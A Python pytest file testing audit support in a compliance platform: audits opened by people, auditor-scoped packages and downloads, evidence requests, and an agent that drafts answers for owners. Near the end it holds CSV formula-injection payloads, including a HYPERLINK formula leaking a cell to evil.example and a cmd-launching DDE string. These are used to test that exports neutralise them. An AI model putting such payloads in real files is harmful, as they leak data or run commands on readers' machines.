"""Audit support: opening an audit, its package, and evidence requests
(DESIGN 6.2; TOOLS 2.9)."""

import pytest

from pallas.jobs import PLATFORM
from tests.conftest import agent, person
from tests.test_controls import A
from tests.test_exceptions import ask, decide, held  # noqa: F401  (a fixture)
from tests.test_expected import add_sub, estate, refused  # noqa: F401  (a fixture)
from tests.test_results import line, trailer
from tests.test_scoping import catalog  # noqa: F401  (a fixture)

ANN = "ann@audit.example"


def draft(service, **kw):
    args = {
        "name": "PCI DSS assessment 2026",
        "period_from": "2026-11-01",
        "period_to": "2026-12-31",
        "source_ids": [A],
        "system_ids": ["sys_pay"],
        "auditors": [ANN],
        "rationale": "The annual assessment.",
        "idempotency_key": "aud",
    }
    return service.draft_audit(agent("gia"), **(args | kw))


@pytest.fixture
def audit(held):  # noqa: F811
    aid = draft(held)["audit_id"]
    held.commit_audit(person("gia"), aid)
    held.audit_id = aid
    return held


def test_an_audit_is_drafted_then_opened_by_a_person(held):  # noqa: F811
    with refused("not_permitted_for_tier"):
        held.draft_audit(
            agent("sam"),
            name="n",
            period_from="2026-11-01",
            period_to="2026-11-30",
            source_ids=[A],
            system_ids=["sys_pay"],
            auditors=[ANN],
            rationale="r",
            idempotency_key="s",
        )
    with refused("invalid_input"):
        draft(held, period_to="2026-10-01", idempotency_key="b")
    with refused("invalid_input"):
        draft(held, period_from="2027-02-01", period_to="2027-03-01", idempotency_key="f")
    with refused("not_found"):
        draft(held, system_ids=["sys_nope"], idempotency_key="n")

    aid = draft(held)["audit_id"]
    # A draft is the governance function's alone: the auditor sees nothing yet.
    assert held.list_audits(agent(ANN)) == []
    with refused("not_found"):
        held.get_audit_package(agent(ANN), aid)
    waiting = held.list_my_actions(person("gia"))["audits_to_open"]
    assert [w["audit_id"] for w in waiting] == [aid]

    with refused("not_permitted_for_tier"):  # an agent drafts; a person opens
        held.commit_audit(agent("gia"), aid)
    with refused("not_permitted_for_tier"):
        held.commit_audit(person("dana"), aid)
    assert held.commit_audit(person("gia"), aid)["state"] == "open"
    [seen] = held.list_audits(agent(ANN.upper()))
    assert seen["audit_id"] == aid and seen["opened_by"] == "gia"
    assert held.list_audits(agent("sam")) == []


def test_the_package_cites_results_and_says_what_they_cannot_answer(audit):
    aid = audit.audit_id
    package = audit.get_audit_package(agent(ANN), aid)
    assert package["as_of"] == "2026-12-01"
    [system] = package["systems"]
    [control] = system["expected_controls"]
    assert control["sub_control_id"] == audit.any_sub and control["owner"] == "dana"
    assert control["requirements"][0]["source_id"] == A
    assert control["result"] == "absent" and control["cited"] is None
    assert control["answer_by_hand"] == ["no result has been read"]
    assert package["counts"]["to_answer_by_hand"] == 1
    assert {c["kind"] for c in package["changes"]} == {"expected_control"}

    # A result read: cited, with the part of the period it was not there for.
    audit.sync_control_results(
        PLATFORM, [line(60, audit.any_sub, "conforms"), trailer(60, 1)], snapshot=True
    )
    [control] = audit.get_audit_package(agent(ANN), aid)["systems"][0]["expected_controls"]
    assert control["result"] == "conforms"
    assert control["cited"]["evidence"][0]["sources"] == ["aws"]
    assert [r["result"] for r in control["results_in_period"]] == ["conforms"]
    assert control["answer_by_hand"] == ["no result was read for the start of the period"]

    # Unbound later: said so, and the earlier conforms is still cited.
    audit.sync_control_results(PLATFORM, [line(61, audit.any_sub, "unbound")], snapshot=False)
    [control] = audit.get_audit_package(agent(ANN), aid)["systems"][0]["expected_controls"]
    assert [r["result"] for r in control["results_in_period"]] == ["conforms", "unbound"]
    assert "unbound now" in control["answer_by_hand"]

    # A granted exception is in the package, and in what changed.
    decide(audit, ask(audit, audit.any_sub)["exception_id"])
    package = audit.get_audit_package(agent(ANN), aid)
    [exc] = package["exceptions"]
    assert exc["granted_by"] == "dana" and exc["until"] == "2027-03-31"
    assert "exception" in {c["kind"] for c in package["changes"]}

    with refused("invalid_input"):
        audit.get_audit_package(agent(ANN), aid, as_of="2026-10-31")
    with refused("invalid_input"):
        audit.get_audit_package(agent(ANN), aid, as_of="2026-12-20")  # not yet
    with refused("not_found"):  # nobody else reads it
        audit.get_audit_package(agent("sam"), aid)


def test_an_evidence_request_goes_to_the_controls_owner(audit):
    aid = audit.audit_id

    def raise_(who, **kw):
        args = {
            "system_id": "sys_pay",
            "sub_control_id": audit.any_sub,
            "request": "Show the last quarterly review of accounts.",
            "rationale": "Sampled for testing.",
            "idempotency_key": "r1",
        }
        return audit.raise_evidence_request(who, aid, **(args | kw))

    with refused("not_found"):
        raise_(agent("sam"))
    with refused("invalid_input"):
        raise_(agent(ANN), system_id="sys_wiki", idempotency_key="r2")
    with refused("invalid_input"):
        raise_(agent(ANN), common_control_id="cc_ac-1", idempotency_key="r3")
    asked = raise_(agent(ANN))
    assert asked["assigned_to"] == "dana"
    rid = asked["request_id"]

    [todo] = audit.list_my_actions(person("dana"))["evidence_requests_to_answer"]
    assert todo["request_id"] == rid and todo["system_name"] == "Payments"
    assert [x["request_id"] for x in audit.list_evidence_requests(agent("dana"))] == [rid]
    assert audit.list_evidence_requests(agent("sam")) == []

    def answer(who, key="a1"):
        return audit.answer_evidence_request(
            who,
            rid,
            reference="https://evidence.example/reviews/2026-q4",
            rationale="The Q4 review, signed off.",
            idempotency_key=key,
        )

    with refused("not_found"):
        answer(agent("sam"))
    assert answer(agent("dana"))["state"] == "answered"
    with refused("conflict"):
        answer(agent("dana"), "a2")
    [seen] = audit.list_evidence_requests(agent(ANN), aid, state="answered")
    assert seen["answer"]["reference"].startswith("https://evidence.example")
    assert audit.list_my_actions(person("dana"))["evidence_requests_to_answer"] == []

    # Closed, the auditor reads nothing more of it.
    with refused("not_permitted_for_tier"):
        audit.close_audit(agent("gia"), aid)
    audit.close_audit(person("gia"), aid)
    assert audit.list_audits(agent(ANN)) == []
    with refused("not_found"):
        audit.get_audit_package(agent(ANN), aid)
    assert audit.get_audit_package(person("gia"), aid)["audit"]["state"] == "closed"


# --- an auditor from outside is held to their audit (STACK 10) --------------------------


def test_an_auditor_from_outside_reads_their_audit_and_nothing_else(audit):
    from pallas.model import Principal
    from pallas.tools import build_server
    from tests.test_tools import refused as tool_refused
    from tests.test_tools import tool

    aid = audit.audit_id
    assert audit.is_guest(agent(ANN))
    # Staff named as auditors stay staff: a role, or a place in the directory.
    assert not audit.is_guest(agent("gia"))
    assert not audit.is_guest(agent("sam"))  # named on no audit

    ann = build_server(audit, Principal(id=ANN))
    assert [a["audit_id"] for a in tool(ann, "list_audits")["items"]] == [aid]
    assert tool(ann, "get_audit_package", audit_id=aid)["counts"]["systems"] == 1
    for name, args in (
        ("list_documents", {}),
        ("get_control", {"control_id": "cc_ac-1"}),
        ("list_my_actions", {}),
        ("list_expected_controls", {"system_id": "sys_pay"}),
    ):
        tool_refused(ann, name, "not_permitted_for_tier", **args)

    # Once the audit closes they are still a guest, and read nothing at all.
    audit.close_audit(person("gia"), aid)
    assert tool(ann, "list_audits")["items"] == []
    tool_refused(ann, "list_documents", "not_permitted_for_tier")


def test_an_auditor_from_outside_is_shown_no_pages(audit):
    from tests.idp import Idp
    from tests.test_web import Browser

    browser = Browser(audit, Idp())
    browser.sign_in(ANN)
    page = browser.client.get("/documents")
    assert page.status_code == 403 and "Nothing else on\nthese pages is for an auditor" in page.text
    assert 'href="/documents"' not in page.text  # and no way into the rest
    # What they are shown is the way to download their audit.
    link = f"/audits/{audit.audit_id}/package"
    assert link in page.text and "PCI DSS assessment 2026" in page.text
    got = browser.client.get(link)
    assert got.status_code == 200 and got.headers["content-type"] == "application/zip"
    assert f'filename="{audit.audit_id}-as-of-2026-12-01.zip"' in got.headers["content-disposition"]
    assert "manifest.json" in unzip(got.content)
    # Nothing else of ours, and not once the audit has closed.
    assert browser.client.get("/audits").status_code == 403
    audit.close_audit(person("gia"), audit.audit_id)
    assert browser.client.get(link).status_code == 404
    assert "No audit is open to you" in browser.client.get("/").text
    browser = Browser(audit, Idp())
    browser.sign_in("gia")
    assert browser.client.get("/documents").status_code == 200


def test_a_person_opens_and_closes_an_audit_in_the_web_view(held):  # noqa: F811
    from pallas import web
    from tests.idp import Idp
    from tests.test_web import Browser

    aid = draft(held)["audit_id"]
    other = Browser(held, Idp())
    other.sign_in("dana")
    assert "There are no audits you can read" in other.client.get("/audits").text
    assert other.post(f"/audits/{aid}", decision="approve").status_code == 400
    assert "Open an audit" not in other.client.get("/approvals").text

    browser = Browser(held, Idp())
    browser.sign_in("gia")
    assert "Audits: to open in person" in browser.client.get("/").text
    page = browser.client.get("/approvals").text
    assert "Open an audit: PCI DSS assessment 2026" in page
    assert ANN in page and "Payments" in page and "2026-11-01" in page
    done = browser.post(f"/audits/{aid}", decision="approve")
    assert done.status_code == 303 and done.headers["location"].startswith("/audits")
    [seen] = held.list_audits(agent(ANN))
    assert seen["state"] == "open" and seen["opened_by"] == "gia"
    # The entry is the person's own, signed in.
    [entry] = [e for e in held.store.entries() if e.type == "audit_opened"]
    assert entry.principal == "gia"

    listing = browser.client.get("/audits").text
    assert "PCI DSS assessment 2026" in listing and "0 open, 0 answered" in listing
    assert "Close</button>" in listing
    # Closing needs a fresh sign-in: a stale one is shown a link back to the audits.
    browser.now += web.FRESH_SECONDS + 1
    listing = browser.client.get("/audits").text
    assert "Close</button>" not in listing and "Sign in again to close" in listing
    stale = browser.post(f"/audits/{aid}", decision="close")
    assert stale.status_code == 403 and "location" not in stale.headers
    assert 'href="/login?fresh=1&amp;next=/audits"' in stale.text
    assert held.list_audits(agent(ANN)) != []
    browser.sign_in("gia", "/login?fresh=1&next=/audits")
    assert browser.post(f"/audits/{aid}", decision="close").status_code == 303
    assert held.list_audits(agent(ANN)) == []
    assert "closed" in browser.client.get("/audits").text
    # Staff still download a closed audit's package; others are not shown it.
    got = browser.client.get(f"/audits/{aid}/package")
    assert got.status_code == 200 and got.content.startswith(b"PK")
    assert other.client.get(f"/audits/{aid}/package").status_code == 404


def unzip(content: bytes) -> dict[str, bytes]:
    import io
    import zipfile

    with zipfile.ZipFile(io.BytesIO(content)) as z:
        return {n.split("/", 1)[1]: z.read(n) for n in z.namelist()}


def test_the_package_names_the_scoping_rules_for_its_sources(audit):
    [rule] = audit.get_audit_package(agent(ANN), audit.audit_id)["scoping"]["rules"]
    assert rule["applies"] == {"source_key": "example"}


def test_the_package_downloads_as_one_file_an_auditor_can_check(audit):
    import csv
    import hashlib
    import io
    import json

    aid = audit.audit_id
    audit.raise_evidence_request(
        agent(ANN),
        aid,
        system_id="sys_pay",
        sub_control_id=audit.any_sub,
        request="The Q4 access review, with who signed it off.",
        rationale="Sampling the quarterly review.",
        idempotency_key="e1",
    )
    bundle = audit.get_audit_bundle(agent(ANN), aid)
    assert bundle["filename"] == f"{aid}-as-of-2026-12-01.zip"
    files = unzip(bundle["content"])
    manifest = json.loads(files["manifest.json"])
    assert manifest["audit_id"] == aid and manifest["as_of"] == "2026-12-01"
    assert manifest["counts"]["evidence_requests"] == 1
    # Every other file is listed with its hash, and nothing is left out.
    assert {f["path"] for f in manifest["files"]} == set(files) - {"manifest.json"}
    for f in manifest["files"]:
        assert hashlib.sha256(files[f["path"]]).hexdigest() == f["sha256"]

    package = json.loads(files["package.json"])
    assert package["cursor"] == manifest["cursor"]
    assert package["evidence_requests"][0]["request"].startswith("The Q4 access review")

    def table(name):
        return list(csv.DictReader(io.StringIO(files[f"tables/{name}"].decode())))

    [row] = table("expected_controls.csv")
    assert row["system_name"] == "Payments" and row["owner"] == "dana"
    assert row["result"] == "absent" and row["answer_by_hand"] == "no result has been read"
    assert row["requirements"].startswith(A)
    [asked] = table("evidence_requests.csv")
    assert asked["state"] == "open" and asked["assigned_to"] == "dana"
    assert table("scoping_rules.csv")[0]["applies_to"] == "example"
    assert "README.txt" in files and b"Pallas holds no evidence" in files["README.txt"]

    # The same package gives the same bytes.
    from pallas import auditbundle

    package = audit.get_audit_package(agent(ANN), aid)
    built = [auditbundle.build(package, {}, [])[1] for _ in range(2)]
    assert built[0] == built[1]
    with refused("not_found"):
        audit.get_audit_bundle(agent("sam"), aid)


def test_a_document_in_force_is_in_the_download_in_full(audit):
    from pallas.model import Op

    markdown = "# Access Policy\n\n[stm_ACC_001] Access is reviewed every quarter.\n"
    with audit.store.transaction() as tx:
        tx.append(
            "test",
            person("gia"),
            "A published policy",
            ops=[
                Op(
                    op="put",
                    kind="document",
                    id="doc_acc",
                    data={"kind": "policy", "title": "Access Policy", "owner": "olga"},
                ),
                Op(
                    op="put",
                    kind="document_version",
                    id="doc_acc@1",
                    data={
                        "document_id": "doc_acc",
                        "version": 1,
                        "effective_from": "2026-10-01",
                        "approved_by": "anton",
                        "approved_at": "2026-09-30",
                        "statements": {"stm_ACC_001": "Access is reviewed every quarter."},
                        "markdown": markdown,
                    },
                ),
            ],
        )
    files = unzip(audit.get_audit_bundle(person("gia"), audit.audit_id)["content"])
    text = files["documents/doc_acc-1.md"].decode()
    assert "Access Policy, version 1 (policy)" in text and "Approved by anton" in text
    assert text.endswith(markdown)


# --- the Audit agent -----------------------------------------------------------------------


def ask_for(service, text="The Q4 access review, with who signed it off.", key="e1"):
    return service.raise_evidence_request(
        agent(ANN),
        service.audit_id,
        system_id="sys_pay",
        sub_control_id=service.any_sub,
        request=text,
        rationale="Sampling.",
        idempotency_key=key,
    )["request_id"]


def test_an_audit_job_is_queued_once_for_each_new_request(audit):
    rid = ask_for(audit)
    with refused("not_permitted_for_tier"):
        audit.queue_audit_jobs(person("dana"))
    out = audit.queue_audit_jobs(person("gia"))
    assert out["requests"] == [rid] and len(out["jobs"]) == 1
    assert audit.queue_audit_jobs(PLATFORM)["jobs"] == []
    # A request in a closed audit is not worked on.
    ask_for(audit, "Another", "e2")
    audit.close_audit(person("gia"), audit.audit_id)
    assert audit.queue_audit_jobs(PLATFORM)["jobs"] == []


def _about(service, job_id):
    with service.store.reader() as r:
        return r.get("job", job_id)["context"]["item_ids"][0]


def test_the_agent_drafts_from_what_pallas_holds_and_the_owner_answers(audit):
    audit.sync_control_results(
        PLATFORM, [line(60, audit.any_sub, "conforms"), trailer(60, 1)], snapshot=True
    )
    rid = ask_for(audit)
    other = ask_for(audit, "Something else", "e2")
    jobs = audit.queue_audit_jobs(PLATFORM)["jobs"]
    [job_id] = [j for j in jobs if _about(audit, j) == rid]
    audit.start_job(job_id)
    me = audit.principal_for_job(job_id)

    view = audit.get_job(me)
    assert view["request"]["untrusted_request"].startswith("The Q4 access review")
    assert view["request"]["system_name"] == "Payments"
    [control] = view["controls"]
    assert control["cite"] == f"result:{audit.any_sub}" and control["result"] == "conforms"
    assert control["results_in_period"][0]["cite"] == f"result:{audit.any_sub}@60"

    def draft(**kw):
        args = {
            "answers": "in_part",
            "cites": [f"result:{audit.any_sub}"],
            "note": "Nomos read the review as done; the sign-off is not held.",
            "rationale": "r",
            "idempotency_key": "d",
        } | kw
        return audit.draft_evidence_answer(me, kw.pop("request_id", rid), **args)

    with refused("invalid_input"):
        draft(cites=["document:doc_nope@1"], idempotency_key="x1")
    with refused("invalid_input"):
        draft(answers="not", idempotency_key="x2")  # cites, yet says nothing answers
    with refused("invalid_input"):
        draft(cites=[], idempotency_key="x3")
    with refused("not_permitted_for_tier"):
        audit.draft_evidence_answer(
            me, other, answers="not", cites=[], note="n", rationale="r", idempotency_key="x4"
        )
    drafted = draft()
    assert drafted["reference"].startswith(f"Pallas audit package {audit.audit_id}, as of")
    assert "conforms" in drafted["reference"] and "Nomos cursor 60" in drafted["reference"]
    with refused("conflict"):
        draft(idempotency_key="again")

    # The owner sees it, and answers in person, taking the drafted reference.
    [todo] = [
        x
        for x in audit.list_my_actions(person("dana"))["evidence_requests_to_answer"]
        if x["request_id"] == rid
    ]
    assert todo["draft_answer"]["answers"] == "in_part"
    with refused("not_found"):  # the agent never answers: it is not the owner
        audit.answer_evidence_request(me, rid, rationale="r", idempotency_key="a0")
    audit.answer_evidence_request(
        person("dana"), rid, rationale="Signed off by me on 2026-10-03.", idempotency_key="a1"
    )
    [done] = audit.list_evidence_requests(agent(ANN), state="answered")
    assert done["answer"]["reference"] == drafted["reference"]
    # With nothing drafted, the owner must say where the evidence is.
    with refused("invalid_input"):
        audit.answer_evidence_request(person("dana"), other, rationale="r", idempotency_key="a2")


def test_the_draft_is_shown_to_the_owner_at_home(audit):
    from tests.idp import Idp
    from tests.test_web import Browser

    rid = ask_for(audit)
    [job_id] = audit.queue_audit_jobs(PLATFORM)["jobs"]
    audit.start_job(job_id)
    audit.draft_evidence_answer(
        audit.principal_for_job(job_id),
        rid,
        answers="not",
        cites=[],
        note="Pallas holds no result for it yet: attach the signed review.",
        rationale="r",
        idempotency_key="d",
    )
    browser = Browser(audit, Idp())
    browser.sign_in("dana")
    home = browser.client.get("/").text
    assert "Pallas holds none of it:" in home and "attach the signed review" in home


class Queries:
    """Counts the statements sent to the database while it is entered."""

    def __init__(self, monkeypatch):
        import psycopg

        self.n = 0
        real = psycopg.Cursor.execute

        def counted(cur, *a, **kw):
            self.n += 1
            return real(cur, *a, **kw)

        monkeypatch.setattr(psycopg.Cursor, "execute", counted)


def _put_many(service, n, start):
    from pallas.model import Op

    ops = []
    for i in range(start, start + n):
        did = f"doc_pol_filler_{i}"
        ops += [
            Op(
                op="put",
                kind="document",
                id=did,
                data={"kind": "policy", "title": f"Filler {i}", "owner": "dana", "version": 1},
            ),
            Op(
                op="put",
                kind="document_version",
                id=f"{did}@1",
                data={
                    "document_id": did,
                    "version": 1,
                    "effective_from": "2026-11-15",
                    "approved_by": "anton",
                    "statements": {},
                    "markdown": "# Filler\n",
                },
            ),
            Op(
                op="put",
                kind="acknowledgement",
                id=f"p{i}@example.com|{did}",
                data={
                    "person": f"p{i}@example.com",
                    "document_id": did,
                    "version": 1,
                    "on": "2026-11-20",
                },
            ),
        ]
    with service.store.transaction() as tx:
        tx.append("scenario", PLATFORM, "filler", ops=ops)


def test_the_package_takes_as_many_queries_however_much_it_holds(audit, monkeypatch):
    """Issue #30: reading the package once per document, acknowledgement or
    system made it slower with every one of them."""
    aid = audit.audit_id
    q = Queries(monkeypatch)

    def count(audit_id=aid):
        q.n = 0
        audit.get_audit_bundle(agent(ANN), audit_id)
        return q.n

    _put_many(audit, 1, 0)
    small = count()
    _put_many(audit, 2, 1)
    assert count() == small
    _put_many(audit, 30, 3)
    bundle = audit.get_audit_bundle(agent(ANN), aid)
    assert bundle["manifest"]["counts"]["documents"] >= 33
    assert count() == small

    # Three systems cost what one does.
    three = draft(audit, system_ids=["sys_pay", "sys_wiki", "sys_lab"], idempotency_key="three")
    audit.commit_audit(person("gia"), three["audit_id"])
    assert count(three["audit_id"]) == small


@pytest.mark.parametrize(
    "text",
    [
        '=HYPERLINK("https://evil.example/?"&A1,"Click")',
        "+1+cmd|' /C calc'!A0",
        "-2+3",
        "@SUM(A1:A9)",
        "\t=1+1",
        "\r=1+1",
        "  =1+1",
        "\u00a0=1+1",
        "\uff1d1+1",
    ],
)
def test_a_csv_cell_a_spreadsheet_would_run_is_kept_as_text(text):
    """Issue #31."""
    from pallas.auditbundle import _cell

    assert _cell(text) == "'" + text


def test_ordinary_csv_cells_are_left_as_they_are():
    from pallas.auditbundle import _cell

    for value, shown in [
        ("Please provide the MFA policy.", "Please provide the MFA policy."),
        ("2026-12-01", "2026-12-01"),
        (-3, "-3"),
        (None, ""),
        ({"a": 1}, '{"a": 1}'),
        ("Payments (tier 1)", "Payments (tier 1)"),
    ]:
        assert _cell(value) == shown


def test_an_auditors_formula_reaches_the_bundle_as_text(audit):
    import csv
    import io
    import zipfile

    audit.raise_evidence_request(
        agent(ANN),
        audit.audit_id,
        system_id="sys_pay",
        sub_control_id=audit.any_sub,
        request='=HYPERLINK("https://evil.example/?"&A1,"See the policy")',
        rationale="r",
        idempotency_key="evil",
    )
    bundle = audit.get_audit_bundle(agent(ANN), audit.audit_id)
    with zipfile.ZipFile(io.BytesIO(bundle["content"])) as z:
        [name] = [n for n in z.namelist() if n.endswith("evidence_requests.csv")]
        rows = list(csv.DictReader(io.StringIO(z.read(name).decode())))
        raw = [n for n in z.namelist() if n.endswith("package.json")]
        package = z.read(raw[0]).decode()
    assert rows[0]["request"].startswith("'=HYPERLINK(")
    assert '"request": "=HYPERLINK(' in package  # the JSON keeps it as written
